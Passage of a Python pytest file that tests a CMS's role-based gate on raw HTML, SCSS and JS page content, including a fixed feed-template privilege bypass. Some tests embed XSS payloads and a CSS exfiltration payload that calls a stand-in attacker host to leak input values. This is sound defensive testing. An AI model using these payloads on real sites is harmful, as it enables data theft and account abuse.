            elif isinstance(terminal, type) and issubclass(terminal, BaseModel):
                yield from _walk_str_paths(terminal, f"{prefix}{name}{suffix}.", seen)
            elif terminal is str:
                yield f"{prefix}{name}{suffix}"


def test_ac_01a_06_every_string_field_in_the_write_tree_is_classified() -> None:
    """AC-01a.06 — fail-closed on the enumeration (Orly's generalization).

    Walks PageCreate + PageUpdate to every string leaf and asserts each one is
    EITHER gated by the privilege tables OR explicitly reviewed-as-unprivileged.
    A newly added string field satisfies neither and fails here.

    Asserted in BOTH directions — an unclassified NEW field fails, and a STALE entry
    (renamed/removed field still listed) fails too, so the registry cannot rot into a
    list of fields that no longer exist while looking thorough.
    """
    walked = set(_walk_str_paths(PageCreate)) | set(_walk_str_paths(PageUpdate))
    classified = _GATED_PATHS | set(_REVIEWED_UNPRIVILEGED)

    unclassified = walked - classified
    assert not unclassified, (
        "New string field(s) in the page-write payload with no privilege decision:\n  "
        + "\n  ".join(sorted(unclassified))
        + "\n\nThis is the check that `feeds[].item_html` needed and did not have. "
        "Decide for each: does it reach a RAW render (dangerouslySetInnerHTML, an "
        "inline <style>, a verbatim template)? If yes, add it to the gate's tables in "
        "core/content_privilege.py. If no, add it to _REVIEWED_UNPRIVILEGED with the "
        "reason it is safe. Do not add it to the allowlist to make this test pass."
    )

    stale = classified - walked
    assert not stale, (
        "Privilege registry names path(s) that no longer exist in the schema:\n  "
        + "\n  ".join(sorted(stale))
        + "\n\nA renamed or removed field leaves the gate guarding nothing."
    )


def test_the_enumeration_test_would_have_caught_the_sec_01a_bypass() -> None:
    """Proves the mechanism, not the current state.

    `feeds[].item_html` is the field that got missed. Assert it is reachable by the
    walker and is currently classified as GATED — i.e. had this test existed when
    FEEDS-02 landed, the field would have been unclassified and the build would have
    failed until someone decided. Without this, `test_ac_..._is_classified` could pass
    for a walker that silently fails to reach feeds[] at all.
    """
    walked = set(_walk_str_paths(PageUpdate))
    assert "feeds[].item_html" in walked, "the walker no longer reaches feeds[] at all"
    assert "feeds[].item_css" in walked
    assert "feeds[].item_html" in _GATED_PATHS
    assert "feeds[].item_html" not in _REVIEWED_UNPRIVILEGED
    # And the walker really does reach the deep block model, not just the top level.
    assert "blocks[].js" in walked
    assert "blocks[].questions[].answer[].inlines[].text" in walked


def test_hero_text_code_slot_is_reached_and_gated() -> None:
    """HERO-02 — the fourth raw-code container is walked AND gated, per field.

    Same shape as the SEC-01a proof above, for the same reason: without asserting the
    walker actually reaches `hero_text.code`, the classification test could pass on a
    walker that never descends into the composition at all — green for the wrong reason,
    which is exactly how `feeds[]` stayed open.

    The per-field tier split is asserted here rather than assumed: an editor who could
    ship JS through the hero while being refused the `js` buffer would make the agency
    tier decorative (SEC-01), and the hero is a new door onto the same room.
    """
    walked = set(_walk_str_paths(PageUpdate))
    for field in ("html", "scss", "js"):
        path = f"hero_text.code.{field}"
        assert path in walked, f"the walker no longer reaches {path}"
        assert path in _GATED_PATHS
        assert path not in _REVIEWED_UNPRIVILEGED
    # The hero's author TEXT is reached too — otherwise those fields would be
    # "classified" only because the walker never saw them.
    assert "hero_text.headline" in walked
    assert "hero_text.cta.href" in walked

    # The gate's own decision, not just the registry's: js is agency, html/scss editor.
    demands = dict(
        content_demands(
            {"hero_text": {"code": {"html": "<div></div>", "scss": "a{}", "js": "x()"}}}
        )
    )
    assert demands["hero_text.code.js"] == ROLES_AGENCY_TIER
    assert demands["hero_text.code.html"] == ROLES_EDITOR_TIER
    assert demands["hero_text.code.scss"] == ROLES_EDITOR_TIER
    # Presence alone is privileged — an empty slot is still a raw-code surface.
    presence = dict(content_demands({"hero_text": {"code": {}}}))
    assert presence["hero_text.code (code block)"] == ROLES_EDITOR_TIER


def test_hero_text_without_a_code_slot_demands_nothing() -> None:
    """An `author` writing hero COPY must not be refused (HERO-02).

    The gate is deliberately not "hero_text is privileged" — only its code slot is.
    Getting this wrong in the safe direction would still be a bug: the Hero Text layout
    is an authoring surface, and locking `author` out of writing a headline would make
    the whole feature editor-only for no security reason.
    """
    assert content_demands({"hero_text": {"headline": "Hello", "body": "World"}}) == []
    assert content_demands({"hero_text": {"cta": {"label": "Go", "href": "/x"}}}) == []
    assert content_demands({"hero_text": None}) == []


# ---- AC-01.07 — the truth table (role × content_mode × buffer) -------------


def test_ac_01_07_truth_table_role_x_content_mode_x_buffer() -> None:
    """AC-01.07 — the full decision surface, asserted explicitly as a table.

    Exercises the pure policy (`unmet_demand`) rather than HTTP: the policy is what
    we are pinning, and a table of 40 expected verdicts is only readable if fixtures,
    routing, and DB state are out of the way. The HTTP-level tests below prove the
    policy is actually WIRED to the endpoints.

    Each row: (payload, role) -> allowed?
    """
    # (label, payload) × role -> expected allowed
    cases: list[tuple[str, dict[str, Any], dict[str, bool]]] = [
        (
            "empty buffers, no mode (a Blocks autosave)",
            {"title": "T", "html": "", "js": "", "scss": ""},
            {"agency": True, "admin": True, "editor": True, "author": True},
        ),
        (
            "whitespace-only buffers are still empty",
            {"html": "   \n ", "js": "\t", "scss": " "},
            {"agency": True, "admin": True, "editor": True, "author": True},
        ),
        (
            "content_mode='blocks'",
            {"content_mode": "blocks"},
            {"agency": True, "admin": True, "editor": True, "author": True},
        ),
        (
            "content_mode='code'",
            {"content_mode": "code"},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "html non-empty",
            {"html": "<p>hi</p>"},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "scss non-empty",
            {"scss": ".a{color:red}"},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "js non-empty — agency only",
            {"js": "fetch('/api/users')"},
            {"agency": True, "admin": False, "editor": False, "author": False},
        ),
        (
            "js + html together — js is the binding constraint",
            {"html": "<p>hi</p>", "js": "alert(1)"},
            {"agency": True, "admin": False, "editor": False, "author": False},
        ),
        (
            "empty CodeBlock — presence alone is editor-tier",
            {"blocks": [{"type": CODE_BLOCK_TYPE}]},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "CodeBlock with html",
            {"blocks": [{"type": CODE_BLOCK_TYPE, "html": "<p>x</p>"}]},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "CodeBlock with js — agency only, same as the buffer",
            {"blocks": [{"type": CODE_BLOCK_TYPE, "js": "alert(1)"}]},
            {"agency": True, "admin": False, "editor": False, "author": False},
        ),
        (
            "CodeBlock nested after a benign block — index walked, not just [0]",
            {
                "blocks": [
                    {"type": "section"},
                    {"type": CODE_BLOCK_TYPE, "js": "alert(1)"},
                ]
            },
            {"agency": True, "admin": False, "editor": False, "author": False},
        ),
        (
            "non-code blocks only — the author's actual surface",
            {"blocks": [{"type": "section"}], "content_mode": "blocks"},
            {"agency": True, "admin": True, "editor": True, "author": True},
        ),
        # --- SEC-01a: feeds[] is the third container -------------------------
        (
            "feed binding with no template — presence is NOT privileged",
            {"feeds": [{"name": "news", "kind": "rss", "url": "https://ex.test/rss"}]},
            {"agency": True, "admin": True, "editor": True, "author": True},
        ),
        (
            "feeds[].item_html — editor-tier (not nonce-blessed)",
            {"feeds": [{"name": "news", "kind": "rss", "item_html": "<img onerror=x>"}]},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "feeds[].item_css — editor-tier; style-src has 'unsafe-inline' (T-T4)",
            {"feeds": [{"name": "news", "kind": "rss", "item_css": "a{background:url(x)}"}]},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "feeds[] second element — every element walked, not just [0]",
            {
                "feeds": [
                    {"name": "a", "kind": "rss"},
                    {"name": "b", "kind": "static", "item_html": "<b>x</b>"},
                ]
            },
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "feeds[].item_html on a module binding — no kind filter",
            {"feeds": [{"name": "n", "kind": "module", "item_html": "<b>x</b>"}]},
            {"agency": True, "admin": True, "editor": True, "author": False},
        ),
        (
            "clean feeds + a code block — the CodeBlock is still the constraint",
            {
                "feeds": [{"name": "news", "kind": "rss"}],
                "blocks": [{"type": CODE_BLOCK_TYPE, "js": "alert(1)"}],
            },
            {"agency": True, "admin": False, "editor": False, "author": False},
        ),
    ]

    failures: list[str] = []
    for label, payload, expected in cases:
        for role in ALL_ROLES:
            allowed = unmet_demand(payload, role) is None
            if allowed != expected[role]:
                failures.append(
                    f"{label!r} × {role}: expected allowed={expected[role]}, got {allowed}"
                )
    assert not failures, "truth-table violations:\n" + "\n".join(failures)


def test_truth_table_covers_every_role_and_an_unknown_role_gets_nothing() -> None:
    """Fail closed on a role we have never heard of (a forged/legacy claim, or a
    tier added to `users.role` without being added to a tier set). `None` covers the
    claims-without-a-role case."""
    for role in (None, "", "root", "superuser", "client"):
        assert unmet_demand({"js": "x"}, role) is not None
        assert unmet_demand({"html": "<p>x</p>"}, role) is not None
        # ...but a payload demanding nothing is still fine — the gate is about
        # content, not about being an authorization system of its own.
        assert unmet_demand({"html": "", "js": ""}, role) is None


def test_content_demands_fails_closed_on_non_string_buffer() -> None:
    """A non-string, non-null buffer demands its tier. Pydantic will 422 it a
    moment later, but this gate runs FIRST and must not be the component that
    decides an odd type is harmless."""
    assert content_demands({"js": 1}) != []
    assert content_demands({"js": {"toString": "x"}}) != []
    assert content_demands({"js": None}) == []


# ---- AC-01.01 / AC-01.02 — author cannot reach the raw-code surface --------


@pytest.mark.asyncio
async def test_ac_01_01_author_cannot_create_code_mode_page(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.01 — POST /api/pages with content_mode='code' as `author` → 403.

    Note this is a case the SCHEMA cannot catch: `PageCreate` does not declare
    `content_mode`, so Pydantic silently drops it and the page would be created in
    the default 'blocks' mode with a 201 — the client's request quietly not honored
    (PQ-5). The gate reads the raw body, so it sees what was actually asked for and
    answers honestly.
    """
    client = await make_role_client(db_session, "author", "cm-author@example.test")
    async with client:
        resp = await client.post(
            "/api/pages",
            json={"slug": "code-attempt", "title": "T", "content_mode": "code"},
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.parametrize("field", ["html", "scss"])
@pytest.mark.asyncio
async def test_ac_01_02_author_cannot_set_html_or_scss_on_create(
    field: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.02 (POST half) — `author` presenting a non-empty html/scss → 403."""
    client = await make_role_client(db_session, "author", f"c-{field}@example.test")
    async with client:
        resp = await client.post(
            "/api/pages",
            json={"slug": f"c-{field}", "title": "T", field: "<p>payload</p>"},
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.parametrize("field", ["html", "scss"])
@pytest.mark.asyncio
async def test_ac_01_02_author_cannot_set_html_or_scss_on_update(
    field: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.02 (PUT half) — on a page the `author` legitimately OWNS. Ownership is
    not the control here; the tier is."""
    client = await make_role_client(db_session, "author", f"u-{field}@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": f"u-{field}", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(f"/api/pages/u-{field}", json=_put_body(**{field: "x{}"}))
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


# ---- AC-01.03 — js is agency-only, even for editor/admin ------------------


@pytest.mark.parametrize("role", ["editor", "admin"])
@pytest.mark.asyncio
async def test_ac_01_03_editor_and_admin_cannot_set_js_on_update(
    role: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.03 — `editor` and `admin` may write html/scss but NOT js. This is the
    tier that stops the CSP-nonce hand-off at everything below JHC itself."""
    client = await make_role_client(db_session, role, f"js-{role}@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": f"js-{role}", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            f"/api/pages/js-{role}",
            json=_put_body(js="fetch('/api/users',{method:'POST'})"),
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.parametrize("role", ["editor", "admin"])
@pytest.mark.asyncio
async def test_ac_01_03_editor_and_admin_cannot_set_js_on_create(
    role: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.03 (POST half)."""
    client = await make_role_client(db_session, role, f"jsc-{role}@example.test")
    async with client:
        resp = await client.post(
            "/api/pages",
            json={"slug": f"jsc-{role}", "title": "T", "js": "alert(1)"},
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


# ---- AC-01.04 — the permitted tiers actually work (no over-blocking) -------


@pytest.mark.asyncio
async def test_ac_01_04_agency_may_set_js(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.04 — `agency` may set js. The gate must not be a wall; ADR-0005's
    authoring capability survives for the tier we do trust with it."""
    client = await make_role_client(db_session, "agency", "js-agency@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": "js-agency", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            "/api/pages/js-agency",
            json=_put_body(js="root.dataset.ready='1';", content_mode="code"),
        )
    assert resp.status_code == 200
    assert resp.json()["js"] == "root.dataset.ready='1';"


@pytest.mark.parametrize("role", ["editor", "admin", "agency"])
@pytest.mark.asyncio
async def test_ac_01_04_editor_tier_may_set_html_and_scss(
    role: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.04 — editor/admin/agency may all set html + scss, and switch a page to
    Code mode."""
    client = await make_role_client(db_session, role, f"ok-{role}@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": f"ok-{role}", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            f"/api/pages/ok-{role}",
            json=_put_body(
                html="<section><p>hello</p></section>",
                scss=".a{color:red}",
                content_mode="code",
            ),
        )
    assert resp.status_code == 200, f"role={role} body={resp.json()}"
    assert resp.json()["html"] == "<section><p>hello</p></section>"
    assert resp.json()["scss"] == ".a{color:red}"
    assert resp.json()["content_mode"] == "code"


@pytest.mark.asyncio
async def test_ac_01_04_agency_may_place_a_code_block(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.04 — the CodeBlock path stays open for agency, js included."""
    client = await make_role_client(db_session, "agency", "cb-agency@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": "cb-agency", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            "/api/pages/cb-agency",
            json=_put_body(
                content_mode="blocks",
                blocks=[{"type": CODE_BLOCK_TYPE, "html": "<p>x</p>", "js": "alert(1)"}],
            ),
        )
    assert resp.status_code == 200
    assert resp.json()["blocks"][0]["js"] == "alert(1)"


# ---- AC-01.05 / AC-01.06 — the Blocks-mode window --------------------------


@pytest.mark.asyncio
async def test_ac_01_05_author_cannot_place_a_code_block(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.05 — a Blocks-mode page carrying a CodeBlock, authored by `author` → 403.

    The window beside the front door: CodeBlock re-opens raw HTML/JS *inside* Blocks
    mode (ADR-0023 Decision 2). Gating the buffers while leaving this open would
    relocate the escalation, not close it.
    """
    client = await make_role_client(db_session, "author", "cb-author@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": "cb-author", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            "/api/pages/cb-author",
            json=_put_body(
                content_mode="blocks",
                blocks=[
                    {"type": "section"},
                    {"type": CODE_BLOCK_TYPE, "html": "<img src=x onerror=alert(1)>"},
                ],
            ),
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.asyncio
async def test_ac_01_05_author_cannot_place_an_empty_code_block(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.05 — even an EMPTY CodeBlock is refused: `author` gets Blocks mode with
    no CodeBlock at all. Allowing the placement and refusing the fill would leave a
    block on the page they can never legally populate."""
    client = await make_role_client(db_session, "author", "cbe-author@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": "cbe-author", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            "/api/pages/cbe-author",
            json=_put_body(content_mode="blocks", blocks=[{"type": CODE_BLOCK_TYPE}]),
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.asyncio
async def test_ac_01_06_author_may_use_blocks_mode_without_a_code_block(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01.06 — `author` creates AND updates a Blocks-mode page with no CodeBlock → 200.

    The load-bearing negative-space test: the fix must not cost the `author` tier
    the thing it exists to do. Mirrors the payload the React editor actually sends
    (`html: blocksMode ? "" : ...` — editor.$slug.tsx), so this passing means the
    real editor still works for an author, not just a hand-made body.
    """
    client = await make_role_client(db_session, "author", "blocks-author@example.test")
    async with client:
        created = await client.post(
            "/api/pages",
            json={"slug": "blocks-ok", "title": "Mine", "html": "", "js": "", "scss": ""},
        )
        assert created.status_code == 201, created.json()
        assert created.json()["content_mode"] == "blocks"

        resp = await client.put(
            "/api/pages/blocks-ok",
            json=_put_body(
                title="Mine v2",
                content_mode="blocks",
                blocks=[{"type": "section"}],
            ),
        )
    assert resp.status_code == 200, resp.json()
    assert resp.json()["title"] == "Mine v2"
    assert len(resp.json()["blocks"]) == 1


# ---- SEC-01a — feeds[] is the third container -----------------------------


def _rss(**over: Any) -> dict[str, Any]:
    binding: dict[str, Any] = {"name": "news", "kind": "rss", "url": "https://ex.test/rss"}
    binding.update(over)
    return binding


# Orly's proof payload, verbatim: not nonce-blessed, so the `onerror` does not fire
# under `script-src 'self' 'nonce-{n}'` — which is why this is High and not Critical.
# The TIER is still violated: an `author` writing editor-tier content.
_PAYLOAD_HTML = "<img src=x onerror=\"fetch('/api/users',{method:'POST',credentials:'include'})\">"
# `style-src` carries 'unsafe-inline' in both variants, so this one actually runs —
# the T-T4 attribute-selector + background:url() exfiltration class, reachable by author.
_PAYLOAD_CSS = "input[value^='a']{background:url('https://attacker.test/a')}"


@pytest.mark.parametrize(
    ("field", "payload"), [("item_html", _PAYLOAD_HTML), ("item_css", _PAYLOAD_CSS)]
)
@pytest.mark.asyncio
async def test_ac_01a_01_author_cannot_set_feed_item_template_on_create(
    field: str,
    payload: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01a.01 — step 1 of Orly's chain (`POST create+feeds as AUTHOR -> 201`) now 403s."""
    client = await make_role_client(db_session, "author", f"fc-{field}@example.test")
    async with client:
        slug = f"fc-{field.replace('_', '-')}"  # slugs are hyphen-only (SLUG_REGEX)
        resp = await client.post(
            "/api/pages",
            json={"slug": slug, "title": "T", "feeds": [_rss(**{field: payload})]},
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.parametrize(
    ("field", "payload"), [("item_html", _PAYLOAD_HTML), ("item_css", _PAYLOAD_CSS)]
)
@pytest.mark.asyncio
async def test_ac_01a_01_author_cannot_set_feed_item_template_on_update(
    field: str,
    payload: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01a.01 (PUT half) — on a page the author OWNS. Ownership is not the control."""
    client = await make_role_client(db_session, "author", f"fu-{field}@example.test")
    async with client:
        slug = f"fu-{field.replace('_', '-')}"
        created = await client.post("/api/pages", json={"slug": slug, "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            f"/api/pages/{slug}",
            json=_put_body(feeds=[_rss(**{field: payload})]),
        )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.parametrize("kind", ["rss", "static", "module"])
@pytest.mark.asyncio
async def test_ac_01a_02_every_binding_kind_is_gated(
    kind: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01a.02 — item_html/item_css live on `_FeedBindingBase`, so EVERY kind
    inherits them. The gate walks feeds[] with no `kind` filter for exactly this
    reason: filtering by kind would re-open the hole for whichever kind is added
    next. Asserted per kind rather than assumed from the base class."""
    bindings: dict[str, dict[str, Any]] = {
        "rss": _rss(item_html=_PAYLOAD_HTML),
        "static": {"name": "news", "kind": "static", "item_html": _PAYLOAD_HTML},
        "module": {
            "name": "news",
            "kind": "module",
            "module_key": "providers",
            "feed_ref": "all",
            "item_html": _PAYLOAD_HTML,
        },
    }
    client = await make_role_client(db_session, "author", f"fk-{kind}@example.test")
    async with client:
        resp = await client.post(
            "/api/pages",
            json={"slug": f"fk-{kind}", "title": "T", "feeds": [bindings[kind]]},
        )
    # 403 must arrive BEFORE any kind-specific validation (e.g. the module binding's
    # UNKNOWN_MODULE_FEED 422) — the gate is a dependency, it runs before the handler.
    assert resp.status_code == 403, f"kind={kind} body={resp.json()}"
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"


@pytest.mark.asyncio
async def test_ac_01a_03_orlys_full_chain_is_broken_at_step_one(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01a.03 — Orly's end-to-end chain, replayed as a real `author` principal.

    Before SEC-01a this ran 201 → 200 → 200 and put live `onerror` markup on a
    published page. The chain now dies at step 1, and — the part that matters — the
    page is never created, so steps 2 and 3 have nothing to reference.
    """
    client = await make_role_client(db_session, "author", "chain@example.test")
    async with client:
        # 1. POST create+feeds as AUTHOR -> was 201
        step1 = await client.post(
            "/api/pages",
            json={
                "slug": "chain",
                "title": "T",
                "feeds": [_rss(item_html=_PAYLOAD_HTML)],
            },
        )
        assert step1.status_code == 403
        assert step1.json()["error"]["code"] == "CONTENT_PRIVILEGE"

        # The page was never created — the gate runs before the handler, so nothing
        # partial landed. Steps 2 (place MediaBlock->feed) and 3 (publish) have no
        # page to act on.
        assert (await client.get("/api/pages/chain")).status_code == 404


@pytest.mark.asyncio
async def test_ac_01a_04_author_may_still_place_a_feed_without_a_template(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01a.04 — the negative space. Unlike a CodeBlock, a feed binding's PRESENCE
    is not privileged: a binding with no item template is just a data source, and an
    `author` may legitimately place one and render it through the built-in default
    markup. The gate must cost them nothing here."""
    client = await make_role_client(db_session, "author", "feed-ok@example.test")
    async with client:
        created = await client.post(
            "/api/pages",
            json={"slug": "feed-ok", "title": "T", "feeds": [_rss(count=5)]},
        )
        assert created.status_code == 201, created.json()
        resp = await client.put(
            "/api/pages/feed-ok",
            json=_put_body(feeds=[_rss(count=7, title="Latest News")]),
        )
    assert resp.status_code == 200, resp.json()
    assert resp.json()["feeds"][0]["count"] == 7


@pytest.mark.parametrize("role", ["editor", "admin", "agency"])
@pytest.mark.asyncio
async def test_ac_01a_05_editor_tier_may_set_feed_templates(
    role: str,
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """AC-01a.05 — editor/admin/agency may all author feed templates. item_html and
    item_css are editor-tier (NOT agency): neither is nonce-blessed, the same
    reasoning that puts the page's own `html` at editor rather than agency."""
    client = await make_role_client(db_session, role, f"ft-{role}@example.test")
    async with client:
        created = await client.post("/api/pages", json={"slug": f"ft-{role}", "title": "T"})
        assert created.status_code == 201
        resp = await client.put(
            f"/api/pages/ft-{role}",
            json=_put_body(
                feeds=[_rss(item_html="<li>{{title}}</li>", item_css=".item{color:red}")]
            ),
        )
    assert resp.status_code == 200, f"role={role} body={resp.json()}"
    assert resp.json()["feeds"][0]["item_html"] == "<li>{{title}}</li>"


# ---- The ruling: an author may not write a page ALREADY in Code mode -------


@pytest.mark.asyncio
async def test_author_cannot_update_a_stored_code_mode_page_they_own(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """The SEC-01 design ruling, at the boundary the payload gate cannot see.

    Scenario that matters: an `editor` is DEMOTED to `author` (or an editor switched
    an author's page to Code mode). The row is Code mode; its whole content surface
    is raw code. Here the PUT presents entirely EMPTY buffers and no content_mode —
    so the payload demands nothing and the router-level gate has no grounds to act.
    The stored-state check (`_require_code_page_tier`) is what refuses it.

    We reject rather than accept-a-no-op (a byte-comparison bug is an escalation
    bug) and rather than silently strip (a 200 for content we discarded is a lie,
    PQ-5). See `_require_code_page_tier`'s docstring for the full reasoning.
    """
    # An editor creates the page and puts it in Code mode.
    editor = await make_role_client(db_session, "editor", "demoted@example.test")
    async with editor as client:
        created = await client.post("/api/pages", json={"slug": "legacy-code", "title": "T"})
        assert created.status_code == 201
        switched = await client.put(
            "/api/pages/legacy-code",
            json=_put_body(html="<p>editor's markup</p>", content_mode="code"),
        )
        assert switched.status_code == 200

    # Reassign the row to an author-tier owner — the demotion, modelled directly.
    page = await db_session.get(Page, uuid.UUID(created.json()["id"]))
    assert page is not None
    page.author = "now-an-author@example.test"
    await db_session.commit()

    author = await make_role_client(db_session, "author", "now-an-author@example.test")
    async with author as client:
        # Empty buffers, no content_mode: the payload itself demands NOTHING.
        resp = await client.put("/api/pages/legacy-code", json=_put_body(title="Retitled"))
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "CONTENT_PRIVILEGE"

    # And the editor's markup is untouched — a refused write wrote nothing.
    await db_session.refresh(page)
    assert page.html == "<p>editor's markup</p>"
    assert page.title == "T"


@pytest.mark.asyncio
async def test_author_may_still_delete_their_own_code_mode_page(
    db_session: AsyncSession,
    _override_get_session_dep: None,
) -> None:
    """The ruling is scoped to UPDATE. Deleting a page you own authors nothing and
    injects nothing; blocking it would strand the owner with no remedy."""
    editor = await make_role_client(db_session, "editor", "del-editor@example.test")
    async with editor as client:
        created = await client.post("/api/pages", json={"slug": "del-code", "title": "T"})
        assert created.status_code == 201
        await client.put(
            "/api/pages/del-code", json=_put_body(html="<p>x</p>", content_mode="code")
        )

    page = await db_session.get(Page, uuid.UUID(created.json()["id"]))
    assert page is not None
    page.author = "del-author@example.test"
    await db_session.commit()

    author = await make_role_client(db_session, "author", "del-author@example.test")
    async with author as client:
        resp = await client.delete("/api/pages/del-code")
    assert resp.status_code == 204


# ---- Wiring / regression edges --------------------------------------------


@pytest.mark.asyncio
async def test_anonymous_write_gets_401_not_403(
    anon_client: Any,
    _override_get_session_dep: None,
) -> None:
    """The gate must not pre-empt the uniform 401 (T-I5/T-S1). An unauthenticated
    caller learns "you are not authenticated" — never "your payload was interesting",
    which would fork the 401 contract and hand an unauthenticated prober a signal."""
    async with anon_client as client:
        resp = await client.post(
            "/api/pages", json={"slug": "anon", "title": "T", "js": "alert(1)"}
        )
    assert resp.status_code == 401
    assert resp.json()["error"]["code"] == "UNAUTHENTICATED"


@pytest.mark.asyncio
async def test_ac_01_08_reads_unaffected_code_page_still_renders_for_anonymous(
    db_session: AsyncSession,
    anon_client: Any,
    _override_get_session_dep: None,
) -> None:
    """AC-01.08 — reads are untouched. The gate is a WRITE control; an existing
    published code-mode page still serves its buffers to the public exactly as
    before. A security fix that dark-ships the customer's live site is not a fix."""
    agency = await make_role_client(db_session, "agency", "read-agency@example.test")
    async with agency as client:
        created = await client.post("/api/pages", json={"slug": "live-code", "title": "Live"})
        assert created.status_code == 201
        published = await client.put(
            "/api/pages/live-code",
            json=_put_body(
                title="Live",
                html="<section><p>public</p></section>",
                js="root.dataset.ready='1';",
                scss=".a{color:red}",
                content_mode="code",
                status="published",
            ),
        )
        assert published.status_code == 200

    async with anon_client as client:
        resp = await client.get("/api/pages/live-code")
    assert resp.status_code == 200
    body = resp.json()
    assert body["html"] == "<section><p>public</p></section>"
    assert body["js"] == "root.dataset.ready='1';"
    assert body["scss"] == ".a{color:red}"
    assert body["content_mode"] == "code"


@pytest.mark.asyncio
async def test_gate_is_attached_to_the_router_not_the_handlers() -> None:
    """The mechanism itself, asserted.

    `enforce_content_privilege` is what makes the gate un-forgettable: any route
    added to this router inherits it. If someone re-declares the router without
    `dependencies=[...]`, the per-endpoint tests above would still pass for the
    endpoints that exist today while every FUTURE handler silently ships ungated.
    This test fails on that change — the mechanism is part of the contract, not an
    implementation detail.
    """
    from core.content_privilege import enforce_content_privilege
    from routers.pages import router

    router_deps = [d.dependency for d in router.dependencies]
    assert enforce_content_privilege in router_deps, (
        "the SEC-01 gate is no longer attached to the pages router — every write "
        "route on it, including ones not yet written, is ungated"
    )


def test_every_mounted_pages_route_runs_the_gate() -> None:
    """BACKLOG-0233 split `routers/pages.py`: the helpers moved to `routers/_pages/`, the routes
    stayed on the one gated router. This walks the MOUNTED app (through included routers,
    `tests/_routes.py`) rather than the router object, so a route served from anywhere else —
    a second router in `_pages`, a copy mounted without the dependency — fails here. It asserts
    the walk found all eleven routes the module docstring lists: a walk that reaches nothing
    passes a "for route in routes" check having checked nothing.
    """
    from core.content_privilege import enforce_content_privilege
    from main import app
    from tests._routes import api_routes

    pages = [r for r in api_routes(app.routes) if r.path.startswith("/api/pages")]
    assert len(pages) == 11, f"expected the 11 documented /api/pages routes, walked {len(pages)}"
    ungated = [
        f"{sorted(r.methods or ())} {r.path}"
        for r in pages
        if enforce_content_privilege not in [d.call for d in r.dependant.dependencies]
    ]
    assert ungated == [], "pages routes without the SEC-01 gate:\n" + "\n".join(ungated)
